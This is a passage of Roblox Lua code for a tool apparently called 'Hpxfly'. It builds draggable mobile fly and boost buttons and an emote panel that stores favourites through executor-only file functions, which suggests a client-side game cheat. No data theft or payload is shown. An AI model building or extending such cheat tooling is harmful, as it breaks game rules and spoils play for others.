				if candidate and not candidate:IsA("GuiButton") then candidate = nil end
				if candidate ~= jumpButton then
					for _, connection in ipairs(jumpConnections) do connection:Disconnect() end
					table.clear(jumpConnections)
					jumpButton = candidate
					if jumpButton then
						table.insert(jumpConnections, jumpButton:GetPropertyChangedSignal("AbsolutePosition"):Connect(layoutShortcuts))
						table.insert(jumpConnections, jumpButton:GetPropertyChangedSignal("AbsoluteSize"):Connect(layoutShortcuts))
					end
				end
				layoutShortcuts()
			end

			local function bindDraggableButton(control, slot, action)
				local gestures = setmetatable({}, { __mode = "k" })
				local pointer
				local diameter = 0
				local customized = false
				local function finishPointer(canceled)
					if not pointer then return end
					local gesture = gestures[pointer]
					gesture.canceled = canceled or pointer.UserInputState == Enum.UserInputState.Cancel
					pointer = nil
				end
				local function moveTo(center, size)
					local shortSide = math.min(size.X, size.Y)
					if shortSide <= 0 or shortSide < diameter then return end
					local edge = math.min(8, (shortSide - diameter) * 0.5) + diameter * 0.5
					control.Position = UDim2.fromScale(
						math.clamp(center.X, edge, size.X - edge) / size.X,
						math.clamp(center.Y, edge, size.Y - edge) / size.Y
					)
				end
				local function positionInPixels(size)
					return Vector2.new(control.Position.X.Scale * size.X, control.Position.Y.Scale * size.Y)
				end
				local function fitShortcut()
					if not control.Parent then return end
					finishPointer(true)
					local size = bounds.AbsoluteSize
					local shortSide = math.min(size.X, size.Y)
					if shortSide <= 0 then return end
					diameter = math.min(shortSide, math.clamp(math.round(shortSide * 0.12), 44, 56))
					control.Size = UDim2.fromScale(diameter / size.X, diameter / size.Y)
					local center = customized and positionInPixels(size) or jumpLayout(slot, size, diameter)
					moveTo(center, size)
				end
				local function updateDrag(input)
					local gesture = gestures[pointer]
					local delta = Vector2.new(input.Position.X, input.Position.Y) - gesture.start
					if not gesture.dragged and delta.Magnitude < math.max(8, diameter * 0.22) then return end
					gesture.dragged = true
					if hudEditing and gesture.editRevision == editRevision then
						customized = true
						moveTo(gesture.center + delta, bounds.AbsoluteSize)
					end
				end
				connect(control.InputBegan, function(input)
					if not mobileGui.Enabled or diameter == 0 then return end
					if input.UserInputType ~= Enum.UserInputType.Touch
						and input.UserInputType ~= Enum.UserInputType.MouseButton1 then return end
					if pointer and (pointer.UserInputState == Enum.UserInputState.End
						or pointer.UserInputState == Enum.UserInputState.Cancel) then
						finishPointer(false)
					end
					if pointer == input then return end
					if pointer then
						gestures[input] = { canceled = true }
						return
					end
					pointer = input
					gestures[input] = {
						start = Vector2.new(input.Position.X, input.Position.Y),
						center = positionInPixels(bounds.AbsoluteSize),
						editRevision = editRevision,
					}
				end)
				connect(inputService.InputChanged, function(input)
					if not pointer then return end
					local mouseDrag = pointer.UserInputType == Enum.UserInputType.MouseButton1
						and input.UserInputType == Enum.UserInputType.MouseMovement
					if input == pointer or mouseDrag then updateDrag(input) end
				end)
				connect(inputService.InputEnded, function(input)
					if not pointer then return end
					local mouseRelease = pointer.UserInputType == Enum.UserInputType.MouseButton1
						and input.UserInputType == Enum.UserInputType.MouseButton1
					if input ~= pointer and not mouseRelease then return end
					if mouseRelease then gestures[input] = gestures[pointer] end
					if input.UserInputType == Enum.UserInputType.Touch
						and input.UserInputState ~= Enum.UserInputState.Cancel then
						updateDrag(input)
					end
					finishPointer(input.UserInputState == Enum.UserInputState.Cancel)
				end)
				connect(inputService.WindowFocusReleased, function() finishPointer(true) end)
				connect(mobileGui:GetPropertyChangedSignal("Enabled"), function()
					if mobileGui.Enabled then
						fitShortcut()
					else
						finishPointer(true)
					end
				end)
				connect(control.Activated, function(input)
					if not mobileGui.Enabled then return end
					if input and input.UserInputState == Enum.UserInputState.Cancel then return end
					local gesture = input and gestures[input]
					if pointer and input and input ~= pointer then return end
					if gesture and (gesture.dragged or gesture.canceled or gesture.activated) then return end
					if gesture then gesture.activated = true end
					if not hudEditing or slot == "lock" then action() end
				end)
				table.insert(shortcutLayouts, fitShortcut)
			end

			local fly, _, flyBorder = makeMobileButton(bounds, "FlyButton", "rbxassetid://75673737775696")
			local config, _, configBorder = makeMobileButton(bounds, "ConfigButton", "rbxassetid://133788644718440")
			local boost, boostBadge, boostBorder = makeMobileButton(bounds, "BoostButton")
			local lock, lockBadge, lockBorder = makeMobileButton(bounds, "LockButton")

			local boostLabel = Instance.new("TextLabel")
			boostLabel.Name = "Nivel"
			boostLabel.BackgroundTransparency = 1
			boostLabel.Size = UDim2.fromScale(1, 1)
			boostLabel.Font = Enum.Font.GothamBold
			boostLabel.TextScaled = true
			boost.BackgroundColor3 = Color3.fromRGB(12, 12, 12)
			boostBorder.Color = Color3.new(1, 1, 1)
			boostLabel.TextColor3 = Color3.new(1, 1, 1)
			Instance.new("UITextSizeConstraint", boostLabel).MaxTextSize = 17
			boostLabel.Parent = boostBadge
			startup.onBoostLevelChanged = function(level)
				boostLabel.Text = "B" .. tostring(level)
			end
			startup.onBoostLevelChanged(0)

			local ink = Color3.fromRGB(10, 10, 10)
			local shackle = Instance.new("Frame")
			shackle.Name = "Arco"
			shackle.AnchorPoint = Vector2.new(0.5, 0.5)
			shackle.Size = UDim2.fromScale(0.36, 0.43)
			shackle.BackgroundTransparency = 1
			shackle.Parent = lockBadge
			local arcCorner = Instance.new("UICorner")
			arcCorner.CornerRadius = UDim.new(0.5, 0)
			arcCorner.Parent = shackle
			local arcStroke = Instance.new("UIStroke")
			arcStroke.Color = ink
			arcStroke.Thickness = 2
			arcStroke.Parent = shackle
			local lockBody = Instance.new("Frame")
			lockBody.Name = "Corpo"
			lockBody.AnchorPoint = Vector2.new(0.5, 0.5)
			lockBody.Position = UDim2.fromScale(0.5, 0.64)
			lockBody.Size = UDim2.fromScale(0.59, 0.38)
			lockBody.BackgroundColor3 = ink
			lockBody.BorderSizePixel = 0
			lockBody.ZIndex = shackle.ZIndex + 1
			lockBody.Parent = lockBadge
			local bodyCorner = Instance.new("UICorner")
			bodyCorner.CornerRadius = UDim.new(0.25, 0)
			bodyCorner.Parent = lockBody
			local function updateLock()
				local white = Color3.fromRGB(245, 245, 245)
				lock.BackgroundColor3 = hudEditing and ink or white
				lockBorder.Color = hudEditing and white or ink
				arcStroke.Color = hudEditing and white or ink
				lockBody.BackgroundColor3 = arcStroke.Color
				for _, border in ipairs({flyBorder, configBorder, boostBorder}) do
					border.Thickness = hudEditing and 3 or 2
				end
				shackle.Position = hudEditing and UDim2.fromScale(0.63, 0.32) or UDim2.fromScale(0.5, 0.41)
				shackle.Rotation = hudEditing and 24 or 0
				lock:SetAttribute("EditandoHUD", hudEditing)
			end
			updateLock()
			bindDraggableButton(fly, "fly", function() runMobileAction("toggleFlight") end)
			bindDraggableButton(config, "gear", function() runMobileAction("toggleFlyMenu") end)
			bindDraggableButton(boost, "boost", function()
				if startup.cycleMobileBoost then startup.cycleMobileBoost() end
			end)
			bindDraggableButton(lock, "lock", function()
				hudEditing = not hudEditing
				editRevision = editRevision + 1
				updateLock()
			end)

			connect(bounds:GetPropertyChangedSignal("AbsoluteSize"), layoutShortcuts)
			connect(bounds:GetPropertyChangedSignal("AbsolutePosition"), layoutShortcuts)
			connect(playerGui.DescendantAdded, function(child)
				if child.Name == "JumpButton" or child.Name == "TouchGui" then refreshJumpButton() end
			end)
			connect(playerGui.DescendantRemoving, function(child)
				if child == jumpButton then task.defer(refreshJumpButton) end
			end)
			refreshJumpButton()
			task.defer(refreshJumpButton)
			connect(inputService:GetPropertyChangedSignal("TouchEnabled"), updateButton)
			connect(inputService:GetPropertyChangedSignal("KeyboardEnabled"), updateButton)
			connect(inputService:GetPropertyChangedSignal("PreferredInput"), updateButton)
			print("[Hpxfly] HUD mobile criado: Voar, Config, Boost e Cadeado")
			updateButton()
		end
		local mobileOk, mobileError = pcall(setupMobileControls)
		if not mobileOk then
			warn("[Hpxfly] Falha nos botoes mobile: " .. tostring(mobileError))
		end
		local lastButtonToggle = 0
		local function handleFlyButtonInput()
			if startup.capturing or os.clock() - lastButtonToggle < 0.25 then
				return
			end
			lastButtonToggle = os.clock()
			toggle("clique no botao Voar")
		end
		connect(button.Executar.Event, handleFlyButtonInput)
		updateButton()
	end

	local activationButton = findActivationButton()
	if activationButton then
		bindActivationButton(activationButton)
	else
		task.spawn(function()
			while not startup.cancelled do
				local button = findActivationButton()
				if button then
					bindActivationButton(button)
					return
				end
				task.wait(0.25)
			end
		end)
	end

end
local function JPYFEI_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Movimento.Acoes.CmdEmotes.AcaoEmotes
    local script = Instance.new("LocalScript")
    script.Name = "AcaoEmotes"
    script.Parent = Converted["_CmdEmotes"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local button = script.Parent
	local Players = game:GetService("Players")
	local UIS = game:GetService("UserInputService")
	local AvatarEditorService = game:GetService("AvatarEditorService")
	local HttpService = game:GetService("HttpService")
	local TweenService = game:GetService("TweenService")
	local RunService = game:GetService("RunService")

	local LocalPlayer = Players.LocalPlayer
	local currentTrack = nil
	local emoteRequestId = 0

	local gui = button:FindFirstAncestorOfClass("ScreenGui")

	-- Evita painéis antigos e conexões visuais duplicadas quando o script é recarregado.
	local painelAntigo = gui and gui:FindFirstChild("EmotePanel")
	if painelAntigo then
		painelAntigo:Destroy()
	end

	local frameManual = gui and gui:FindFirstChild("EmoteFrame", true)
	-- Script-built interface; the old manual frame is hidden to prevent duplicates.
	if frameManual and frameManual:IsA("GuiObject") then
		frameManual.Visible = false
	end
	local usarFrameManual = false


	local favoritos = {}
	local randomEmotes = {}
	local searchResults = {}
	local searchCache = {}
	local catalogCache = {}
	local catalogCacheOrder = {}
	local lastRenderedQuery = nil
	local searchVersion = 0
	local randomLoading = false
	local randomFetchFailed = false
	local randomLoadQueued = false
	local randomProgressToken = nil
	local random = Random.new()

	local FAVORITES_FILE = "HPX_Emote_Favoritos_" .. LocalPlayer.UserId .. ".json"
	local INITIAL_EMOTE_COUNT = 20
	local RANDOM_BATCH_SIZE = 20
	local SEARCH_RESULTS_LIMIT = 120
	local SEARCH_QUERY_LIMIT = 60
	local CATALOG_CACHE_LIMIT = 40
	local RANDOM_SEARCH_TERMS = {
		"",
		"emote",
		"dance",
		"pose",
		"wave",
		"laugh",
		"celebrate",
		"groove",
		"style",
		"sit",
	}
	local STAR_FILLED = "?"
	local STAR_EMPTY = "?"
	local COLORS = {
		panel = Color3.fromRGB(24, 30, 45),
		header = Color3.fromRGB(10, 15, 30),
		border = Color3.fromRGB(36, 0, 54),
		card = Color3.fromRGB(52, 61, 83),
		cardHover = Color3.fromRGB(70, 81, 111),
		cardBorder = Color3.fromRGB(70, 81, 111),
		search = Color3.fromRGB(45, 53, 72),
		searchBorder = Color3.fromRGB(70, 81, 111),
		text = Color3.fromRGB(245, 247, 252),
		muted = Color3.fromRGB(180, 185, 197),
		star = Color3.fromRGB(255, 211, 83),
	}

	local function limparNome(nome)
		nome = tostring(nome or "")
		for _, estrela in ipairs({ "?", "?", "?" }) do
			local prefixo = estrela .. " "
			if nome:sub(1, #prefixo) == prefixo then
				return nome:sub(#prefixo + 1)
			end
		end
		return nome
	end

	local function normalizarTexto(texto)
		texto = limparNome(texto):lower()

		local substituicoes = {
			["á"] = "a", ["à"] = "a", ["ã"] = "a", ["â"] = "a",
			["ä"] = "a", ["å"] = "a",
			["é"] = "e", ["è"] = "e", ["ê"] = "e", ["ë"] = "e",
			["í"] = "i", ["ì"] = "i", ["î"] = "i", ["ï"] = "i",
			["ó"] = "o", ["ò"] = "o", ["õ"] = "o", ["ô"] = "o", ["ö"] = "o",
			["ú"] = "u", ["ù"] = "u", ["û"] = "u", ["ü"] = "u",
			["ç"] = "c",
		}

		for letra, simples in pairs(substituicoes) do
			texto = texto:gsub(letra, simples)
		end

		return texto:gsub("%s+", " "):match("^%s*(.-)%s*$") or ""
	end

	local TERM_ALIASES = {
		gato = { "gato", "cat", "kitten", "kitty", "gatinho", "gatinha" },
		cat = { "cat", "gato", "kitten", "kitty", "gatinho", "gatinha" },
		kitten = { "kitten", "kitty", "cat", "gato", "gatinho", "gatinha" },
		gatinho = { "gatinho", "gatinha", "gato", "cat", "kitten", "kitty" },
		gatinha = { "gatinha", "gatinho", "gato", "cat", "kitten", "kitty" },
		danca = { "danca", "dance", "dancing", "dança" },
		dance = { "dance", "dancing", "danca", "dança" },
		dancing = { "dancing", "dance", "danca", "dança" },
		fofo = { "fofo", "fofa", "cute", "adorable" },
		cute = { "cute", "adorable", "fofo", "fofa" },
		feliz = { "feliz", "happy", "joy", "celebrate" },
		happy = { "happy", "feliz", "joy", "celebrate" },
		acenar = { "acenar", "wave", "hello", "hi" },
		wave = { "wave", "hello", "hi", "acenar" },
		rir = { "rir", "laugh", "laughing", "funny" },
		laugh = { "laugh", "laughing", "funny", "rir" },
		sentar = { "sentar", "sit", "sitting" },
		sit = { "sit", "sitting", "sentar" },
		deitar = { "deitar", "lay", "lying", "lie" },
		lay = { "lay", "lying", "lie", "deitar" },
		pular = { "pular", "jump", "jumping" },
		jump = { "jump", "jumping", "pular" },
		beijo = { "beijo", "kiss", "kissing" },
		kiss = { "kiss", "kissing", "beijo" },
		abraco = { "abraco", "hug", "hugging", "abraçar" },
		hug = { "hug", "hugging", "abraco", "abraçar" },
		chorar = { "chorar", "cry", "crying", "sad" },
		cry = { "cry", "crying", "sad", "chorar" },
		pose = { "pose", "posing" },
		celebracao = { "celebracao", "celebrate", "celebration", "comemorar" },
		celebrate = { "celebrate", "celebration", "celebracao", "comemorar" },
	}

	local function adicionarTermoUnico(lista, vistos, termo)
		termo = normalizarTexto(termo)
		if termo ~= "" and not vistos[termo] then
			vistos[termo] = true
			table.insert(lista, termo)
		end
	end

	local function criarTermosBusca(texto)
		local busca = normalizarTexto(texto)
		if busca == "" then
			return { "" }
		end

		local termos = { busca }
		local palavras = {}
		for palavra in busca:gmatch("%S+") do
			table.insert(palavras, palavra)
		end

		for _, palavra in ipairs(palavras) do
			local aliases = TERM_ALIASES[palavra]
			if aliases then
				local novosTermos = {}
				local vistos = {}

				for _, termoAtual in ipairs(termos) do
					for _, alias in ipairs(aliases) do
						local padrao = palavra:gsub("(%W)", "%%%1")
						local substituido = termoAtual:gsub(padrao, alias, 1)
						adicionarTermoUnico(novosTermos, vistos, substituido)
						if #novosTermos >= 16 then
							break
						end
					end
					if #novosTermos >= 16 then
						break
					end
				end

				termos = novosTermos
			end
		end

		local resultado = {}
		local vistos = {}
		for _, termo in ipairs(termos) do
			adicionarTermoUnico(resultado, vistos, termo)
			if #resultado >= 8 then
				break
			end
		end
		return resultado
	end

	local function nomeCombinaBusca(nome, id, termos)
		local nomeNormalizado = normalizarTexto(nome)
		for _, termo in ipairs(termos) do
			if termo == ""
				or nomeNormalizado:find(termo, 1, true)
				or tostring(id):find(termo, 1, true) then
				return true
			end
		end
		return false
	end

	local function idValido(id)
		return tonumber(id) ~= nil and tonumber(id) > 0
	end

	local function normalizarFavoritos()
		local limpos = {}

		for chave, info in pairs(favoritos) do
			local nome
			local id

			if type(info) == "table" then
				nome = info[1] or info.name
				id = info[2] or info.id or chave
			else
				nome = info
				id = chave
			end

			id = tonumber(id)
			if idValido(id) then
				limpos[tostring(id)] = {
					limparNome(nome or tostring(id)),
					id,
				}
			end
		end

		favoritos = limpos
	end

	-- Carrega favoritos salvos sem quebrar arquivos antigos.
	if isfile and readfile and isfile(FAVORITES_FILE) then
		local ok, data = pcall(function()
			return HttpService:JSONDecode(readfile(FAVORITES_FILE))
		end)

		if ok and type(data) == "table" then
			favoritos = data
			normalizarFavoritos()
		end
	end

	local function salvarFavoritos()
		if writefile then
			pcall(function()
				writefile(FAVORITES_FILE, HttpService:JSONEncode(favoritos))
			end)
		end
	end

	local function favoritar(nome, id)
		id = tonumber(id)
		if not idValido(id) then
			return
		end

		local chave = tostring(id)
		if favoritos[chave] then
			favoritos[chave] = nil
		else
			favoritos[chave] = {
				limparNome(nome),
				id,
			}
		end

		salvarFavoritos()
	end

	local function ordenarPorNome(lista)
		table.sort(lista, function(a, b)
			return normalizarTexto(a[1]) < normalizarTexto(b[1])
		end)
		return lista
	end

	local function favoritosComoLista(texto, termosBusca)
		local resultado = {}
		local busca = normalizarTexto(texto)
		local termos = termosBusca or criarTermosBusca(busca)

		for id, info in pairs(favoritos) do
			local nome = limparNome(info[1])
			if busca == "" or nomeCombinaBusca(nome, id, termos) then
				table.insert(resultado, { nome, tonumber(info[2]) or tonumber(id) })
			end
		end

		return ordenarPorNome(resultado)
	end

	-- PAINEL
	local emoteBox = Instance.new("Frame")
	if not usarFrameManual then
		emoteBox.Name = "EmotePanel"
		emoteBox.Parent = gui
		emoteBox.Size = UDim2.fromScale(0.34, 0.82)
		emoteBox.Position = UDim2.new(0.98, 0, 0.5, 0)
		emoteBox.AnchorPoint = Vector2.new(1, 0.5)
		emoteBox.BackgroundColor3 = COLORS.panel
		emoteBox.BackgroundTransparency = 0.24
		emoteBox.BorderSizePixel = 0
	end
	emoteBox.Visible = false
	emoteBox.Active = true
	if not usarFrameManual then
		emoteBox.ClipsDescendants = true
	end

	if not usarFrameManual then
		local panelAspect = Instance.new("UIAspectRatioConstraint")
		panelAspect.Name = "EmotePanelAspect"
		panelAspect.AspectRatio = 0.88
		panelAspect.AspectType = Enum.AspectType.FitWithinMaxSize
		panelAspect.DominantAxis = Enum.DominantAxis.Width
		panelAspect.Parent = emoteBox

		local function atualizarTamanhoPainel()
			local tela = gui.AbsoluteSize
			if tela.X <= 0 or tela.Y <= 0 then
				return
			end

			local largura = math.min(math.max(tela.X * 0.34, 300), tela.X * 0.92, 456)
			local altura = math.min(tela.Y * 0.82, 520)
			emoteBox.Size = UDim2.fromScale(largura / tela.X, altura / tela.Y)
		end

		local resizeConnection = gui:GetPropertyChangedSignal("AbsoluteSize"):Connect(atualizarTamanhoPainel)
		emoteBox.Destroying:Once(function()
			resizeConnection:Disconnect()
		end)
		atualizarTamanhoPainel()
	end

	local corner = emoteBox:FindFirstChildOfClass("UICorner")
	if not corner and not usarFrameManual then
		corner = Instance.new("UICorner")
		corner.CornerRadius = UDim.new(0, 15)
		corner.Parent = emoteBox
	end

	local stroke = emoteBox:FindFirstChildOfClass("UIStroke")
	if not stroke and not usarFrameManual then
		stroke = Instance.new("UIStroke")
		stroke.Parent = emoteBox
	end

	local borderGradient
	local borderGlowOuter
	local borderGlowInner
	if not usarFrameManual and stroke then
		stroke.Name = "BordaNeon"
		stroke.Color = Color3.fromRGB(255, 255, 255)
		stroke.Thickness = 2
		stroke.Transparency = 0
		stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border

		borderGradient = stroke:FindFirstChildOfClass("UIGradient") or Instance.new("UIGradient")
		borderGradient.Name = "BordaNeonGradient"
		borderGradient.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(25, 65, 190)),
			ColorSequenceKeypoint.new(0.25, Color3.fromRGB(255, 255, 255)),
			ColorSequenceKeypoint.new(0.5, Color3.fromRGB(25, 65, 190)),
			ColorSequenceKeypoint.new(0.75, Color3.fromRGB(255, 255, 255)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(25, 65, 190)),
		})
		borderGradient.Rotation = 0
		borderGradient.Parent = stroke

		borderGlowOuter = Instance.new("UIStroke")
		borderGlowOuter.Name = "BordaGlowExterna"
		borderGlowOuter.Color = Color3.fromRGB(25, 65, 190)
		borderGlowOuter.Transparency = 0.88
		borderGlowOuter.Thickness = 8
		borderGlowOuter.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
		borderGlowOuter.Parent = emoteBox

		borderGlowInner = Instance.new("UIStroke")
		borderGlowInner.Name = "BordaGlowInterna"
		borderGlowInner.Color = Color3.fromRGB(25, 65, 190)
		borderGlowInner.Transparency = 0.76
		borderGlowInner.Thickness = 4
		borderGlowInner.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
		borderGlowInner.Parent = emoteBox
	end

	local panelGradient = emoteBox:FindFirstChildOfClass("UIGradient")
	if not panelGradient and not usarFrameManual then
		panelGradient = Instance.new("UIGradient")
		panelGradient.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(38, 48, 70)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(17, 23, 38)),
		})
		panelGradient.Rotation = 90
		panelGradient.Parent = emoteBox
	end

	if borderGradient then
		task.spawn(function()
			local inicioBorda = os.clock()
			while emoteBox.Parent do
				local tempo = os.clock() - inicioBorda
				borderGradient.Rotation = (tempo * 42) % 360
				local pulso = 0.5 + 0.5 * math.sin(tempo * 2.4)
				borderGlowOuter.Transparency = 0.90 - pulso * 0.08
				borderGlowInner.Transparency = 0.80 - pulso * 0.10
				RunService.Heartbeat:Wait()
			end
		end)
	end

	-- CABEÇALHO
	local topBar = emoteBox:FindFirstChild("TopBar")
	local topBarCriado = not topBar
	if not topBar then
		topBar = Instance.new("Frame")
		topBar.Name = "TopBar"
		topBar.Parent = emoteBox
	end
	if not usarFrameManual or topBarCriado then
		topBar.Size = UDim2.new(1, 0, 0, 60)
		topBar.BackgroundColor3 = COLORS.header
		topBar.BackgroundTransparency = 0.04
		topBar.BorderSizePixel = 0
		topBar.Active = true

		local topCorner = topBar:FindFirstChildOfClass("UICorner") or Instance.new("UICorner")
		topCorner.CornerRadius = UDim.new(0, 13)
		topCorner.Parent = topBar

		local headerGradient = topBar:FindFirstChildOfClass("UIGradient") or Instance.new("UIGradient")
		headerGradient.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(20, 29, 50)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(7, 11, 23)),
		})
		headerGradient.Rotation = 90
		headerGradient.Parent = topBar
	end

	local favButton = topBar:FindFirstChild("FavoritesButton")
	local favButtonCriado = not favButton
	if not favButton then
		favButton = Instance.new("TextButton")
		favButton.Name = "FavoritesButton"
		favButton.Parent = topBar
	end
	if not usarFrameManual or favButtonCriado then
		favButton.Size = UDim2.fromOffset(42, 42)
		favButton.Position = UDim2.fromOffset(10, 9)
		favButton.BackgroundTransparency = 1
		favButton.Text = STAR_FILLED
		favButton.TextColor3 = COLORS.star
		favButton.TextScaled = true
		favButton.Font = Enum.Font.GothamBold
		favButton.AutoButtonColor = false
		favButton.ZIndex = 3
	end

	local title = topBar:FindFirstChild("EmoteTitle")
	local titleCriado = not title
	if not title then
		title = Instance.new("TextLabel")
		title.Name = "EmoteTitle"
		title.Parent = topBar
	end
	if not usarFrameManual or titleCriado then
		title.BackgroundTransparency = 1
		title.Size = UDim2.new(1, -150, 1, 0)
		title.Position = UDim2.fromOffset(66, 0)
		title.Text = "Emotes"
		title.TextColor3 = COLORS.text
		title.Font = Enum.Font.GothamBold
		title.TextSize = 34
		title.TextXAlignment = Enum.TextXAlignment.Center
		title.ZIndex = 2
	end

	local closeButton = topBar:FindFirstChild("CloseButton")
	local closeButtonCriado = not closeButton
	if not closeButton then
		closeButton = Instance.new("TextButton")
		closeButton.Name = "CloseButton"
		closeButton.Parent = topBar
	end
	if not usarFrameManual or closeButtonCriado then
		closeButton.Size = UDim2.fromOffset(44, 44)
		closeButton.Position = UDim2.new(1, -56, 0, 8)
		closeButton.BackgroundTransparency = 1
		closeButton.Text = "×"
		closeButton.TextColor3 = COLORS.text
		closeButton.Font = Enum.Font.Gotham
		closeButton.TextSize = 44
		closeButton.AutoButtonColor = false
		closeButton.ZIndex = 3
	end

	-- BOTÃO DA TECLA: continua disponível, mas não cria uma segunda aba.
	local panelKeyButton = Instance.new("TextButton")
	panelKeyButton.Name = "HotkeyButton"
	panelKeyButton.Parent = emoteBox
	panelKeyButton.Size = UDim2.fromOffset(72, 28)
	panelKeyButton.Position = UDim2.new(1, -88, 1, -43)
	panelKeyButton.Text = "-"
	panelKeyButton.Font = Enum.Font.GothamBold
	panelKeyButton.TextSize = 12
	panelKeyButton.BackgroundColor3 = COLORS.search
	panelKeyButton.BackgroundTransparency = 0.08
	panelKeyButton.TextColor3 = COLORS.text
	panelKeyButton.AutoButtonColor = true
	panelKeyButton.ZIndex = 4

	local keyCorner = Instance.new("UICorner")
	keyCorner.CornerRadius = UDim.new(0, 8)
	keyCorner.Parent = panelKeyButton

	panelKeyButton.Visible = false

	if usarFrameManual then
		-- O layout manual manda: os elementos criados pelo script ficam ocultos.
		if topBarCriado then
			topBar.Visible = false
		end
		if favButtonCriado then
			favButton.Visible = false
		end
		if titleCriado then
			title.Visible = false
		end
		if closeButtonCriado then
			closeButton.Visible = false
		end
		panelKeyButton.Visible = false

		local estrelaManual = emoteBox:FindFirstChild("FavoritesButton", true)
			or emoteBox:FindFirstChild("StarButton", true)
			or emoteBox:FindFirstChild("Star", true)
		if not estrelaManual then
			for _, filho in ipairs(emoteBox:GetChildren()) do
				if filho:IsA("ImageButton") then
					estrelaManual = filho
					break
				end
			end
		end
		if estrelaManual and estrelaManual:IsA("GuiButton") then
			favButton = estrelaManual
			favButton.Visible = true
		end
	end

	-- LISTA ÚNICA: favoritos ficam sempre antes dos aleatórios.
	-- Layout compacto inspirado no frame manual: cards em cima, estrela e busca embaixo.
	if not usarFrameManual then
		topBar.Size = UDim2.new(1, -24, 0, 24)
		topBar.Position = UDim2.fromOffset(12, 0)
		topBar.BackgroundTransparency = 1
		topBar.ZIndex = 4
		title.Visible = false
		closeButton.Visible = false

		local dragGrip = Instance.new("Frame")
		dragGrip.Name = "DragGrip"
		dragGrip.AnchorPoint = Vector2.new(0.5, 0.5)
		dragGrip.Position = UDim2.fromScale(0.5, 0.5)
		dragGrip.Size = UDim2.fromOffset(32, 4)
		dragGrip.BackgroundColor3 = COLORS.muted
		dragGrip.BackgroundTransparency = 0.35
		dragGrip.BorderSizePixel = 0
		dragGrip.ZIndex = 5
		dragGrip.Parent = topBar

		local gripCorner = Instance.new("UICorner")
		gripCorner.CornerRadius = UDim.new(1, 0)
		gripCorner.Parent = dragGrip

		favButton.Parent = emoteBox
		favButton.Visible = true
		favButton.Size = UDim2.fromOffset(34, 34)
		favButton.Position = UDim2.new(0, 10, 1, -46)
		favButton.AnchorPoint = Vector2.new(0, 0)
		favButton.BackgroundTransparency = 1
		favButton.Text = STAR_FILLED
		favButton.TextColor3 = COLORS.star
		favButton.TextScaled = true
		favButton.Font = Enum.Font.GothamBold
		favButton.AutoButtonColor = false
		favButton.ZIndex = 4
	end

	local contentFrame = Instance.new("Frame")
	contentFrame.Name = "EmoteContent"
	contentFrame.Parent = emoteBox
	contentFrame.Size = UDim2.new(1, -24, 1, -80)
	contentFrame.Position = UDim2.fromOffset(12, 24)
	contentFrame.BackgroundTransparency = 1
	contentFrame.BorderSizePixel = 0
	contentFrame.ClipsDescendants = true
	contentFrame.ZIndex = 1

	local manualScroll = usarFrameManual and emoteBox:FindFirstChild("ScrollingFrame", true)
	local scroll = manualScroll or Instance.new("ScrollingFrame")
	if not manualScroll then
		scroll.Name = "EmoteScroll"
		scroll.Parent = contentFrame
		scroll.Size = UDim2.fromScale(1, 1)
		scroll.Position = UDim2.fromScale(0, 0)
		scroll.BackgroundTransparency = 1
		scroll.BorderSizePixel = 0
		scroll.ScrollBarThickness = 6
		scroll.VerticalScrollBarInset = Enum.ScrollBarInset.Always
		scroll.ScrollBarImageColor3 = COLORS.cardHover
		scroll.CanvasSize = UDim2.new()
	end
	scroll.Active = true
	scroll.ScrollingDirection = Enum.ScrollingDirection.Y
	scroll.AutomaticCanvasSize = Enum.AutomaticSize.None
	scroll.ZIndex = 1

	local FILEIRAS_VISIVEIS = 3
	local ESPACO_ENTRE_CARDS = 6
	local MARGEM_GRADE = 3

	local grid = scroll:FindFirstChildOfClass("UIGridLayout") or Instance.new("UIGridLayout")
	grid.Parent = scroll
	if not usarFrameManual then
		grid.CellPadding = UDim2.fromOffset(ESPACO_ENTRE_CARDS, ESPACO_ENTRE_CARDS)
		grid.HorizontalAlignment = Enum.HorizontalAlignment.Center
		grid.SortOrder = Enum.SortOrder.LayoutOrder
	end

	local scrollPadding = scroll:FindFirstChildOfClass("UIPadding") or Instance.new("UIPadding")
	scrollPadding.Parent = scroll
	if not usarFrameManual then
		scrollPadding.PaddingLeft = UDim.new(0, MARGEM_GRADE)
		scrollPadding.PaddingRight = UDim.new(0, MARGEM_GRADE)
		scrollPadding.PaddingTop = UDim.new(0, MARGEM_GRADE)
		scrollPadding.PaddingBottom = UDim.new(0, MARGEM_GRADE)

		local function atualizarGrade()
			local tamanho = scroll.AbsoluteSize
			if tamanho.X <= 0 or tamanho.Y <= 0 then
				return
			end

			local larguraDisponivel = tamanho.X - scroll.ScrollBarThickness - 2 * MARGEM_GRADE
			local colunas = larguraDisponivel >= 400 and 3 or 2
			local larguraCard = math.max(1, math.floor((larguraDisponivel - (colunas - 1) * ESPACO_ENTRE_CARDS) / colunas))
			local alturaDisponivel = tamanho.Y - 2 * MARGEM_GRADE - (FILEIRAS_VISIVEIS - 1) * ESPACO_ENTRE_CARDS
			local alturaCard = math.max(1, math.floor(alturaDisponivel / FILEIRAS_VISIVEIS))

			grid.FillDirectionMaxCells = colunas
			-- A altura usa a área visível, pois o canvas cresce conforme a lista.
			grid.CellSize = UDim2.new(larguraCard / tamanho.X, 0, 0, alturaCard)
		end

		scroll:GetPropertyChangedSignal("AbsoluteSize"):Connect(atualizarGrade)
		atualizarGrade()
	end

	-- Use the manually designed frame as the card template when available.
	local templateEmote = (
		scroll:FindFirstChild("Emote")
			or scroll:FindFirstChild("EmoteTemplate")
			or emoteBox:FindFirstChild("Emote", true)
			or emoteBox:FindFirstChild("EmoteTemplate", true)
	)
	if templateEmote and templateEmote:IsA("GuiObject") then
		templateEmote.Visible = false
		templateEmote.LayoutOrder = -100000
		templateEmote.Parent = emoteBox
	end

